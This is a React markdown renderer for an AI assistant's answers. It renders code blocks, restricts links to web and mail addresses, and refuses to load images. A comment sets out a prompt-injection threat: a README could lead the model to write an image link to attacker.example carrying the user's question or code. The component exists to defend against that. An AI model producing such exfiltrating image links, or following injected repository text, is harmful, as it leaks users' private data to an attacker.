import { useState } from "react";
import ReactMarkdown from "react-markdown";
import remarkGfm from "remark-gfm";
import { Prism as SyntaxHighlighter } from "react-syntax-highlighter";
import { oneDark } from "react-syntax-highlighter/dist/esm/styles/prism";

// react-markdown v10 no longer tells the `code` component whether it is inline.
// Fenced blocks arrive as <pre><code class="language-x">, so blocks are handled
// in `pre` and `code` on its own is always inline: file and function names stay
// in the sentence instead of breaking out into their own block.

function CodeBlock({ language, code }) {
  const [copied, setCopied] = useState(false);

  const copy = async () => {
    try {
      await navigator.clipboard.writeText(code);
      setCopied(true);
      setTimeout(() => setCopied(false), 1500);
    } catch {
      // Clipboard can be unavailable (insecure origin); nothing to recover.
    }
  };

  return (
    <div className="my-3 overflow-hidden rounded-lg border border-gray-800 bg-[#282c34]">
      <div className="flex items-center justify-between bg-gray-800 px-3 py-1 text-xs text-gray-300">
        <span>{language || "text"}</span>
        <button onClick={copy} className="hover:text-white">
          {copied ? "Copied" : "Copy"}
        </button>
      </div>
      <SyntaxHighlighter
        style={oneDark}
        language={language || "text"}
        PreTag="div"
        customStyle={{ margin: 0, borderRadius: 0, fontSize: "0.8125rem" }}
      >
        {code}
      </SyntaxHighlighter>
    </div>
  );
}

// Answers are model output, and the model reads repo text, which is untrusted.
// An image loads by itself, so a README could get the model to write
// ![](https://attacker.example/?q=<question or code>) and the browser would send
// it. Images are therefore never loaded. Links still work, since following one
// takes a click, but only for web and mail URLs, without a referrer, and with
// the destination shown next to the link text.
const SAFE_LINK = /^(https?:|mailto:)/i;

function linkHost(href) {
  try {
    return new URL(href).host;
  } catch {
    return "";
  }
}

function textOf(node) {
  if (typeof node === "string" || typeof node === "number") return String(node);
  if (Array.isArray(node)) return node.map(textOf).join("");
  return node?.props ? textOf(node.props.children) : "";
}

const components = {
  img({ alt }) {
    return (
      <span className="md-blocked-img" title="Images in answers aren't loaded, to keep your data private">
        🖼 image not shown{alt ? `: ${alt}` : ""}
      </span>
    );
  },
  pre({ children }) {
    const child = Array.isArray(children) ? children[0] : children;
    const className = child?.props?.className || "";
    const language = /language-([\w+#-]+)/.exec(className)?.[1];
    const code = String(child?.props?.children ?? "").replace(/\n$/, "");
    return <CodeBlock language={language} code={code} />;
  },
  code({ children }) {
    return <code className="md-inline-code">{children}</code>;
  },
  a({ children, href }) {
    if (!href || !SAFE_LINK.test(href)) return <span>{children}</span>;
    const host = linkHost(href);
    const shown = host && !textOf(children).includes(host);
    return (
      <>
        <a href={href} target="_blank" rel="noopener noreferrer nofollow" referrerPolicy="no-referrer">
          {children}
        </a>
        {shown && <span className="md-link-host"> ({host})</span>}
      </>
    );
  },
  table({ children }) {
    return (
      <div className="md-table">
        <table>{children}</table>
      </div>
    );
  },
};

export default function Markdown({ children }) {
  return (
    <div className="md">
      <ReactMarkdown remarkPlugins={[remarkGfm]} components={components}>
        {children}
      </ReactMarkdown>
    </div>
  );
}
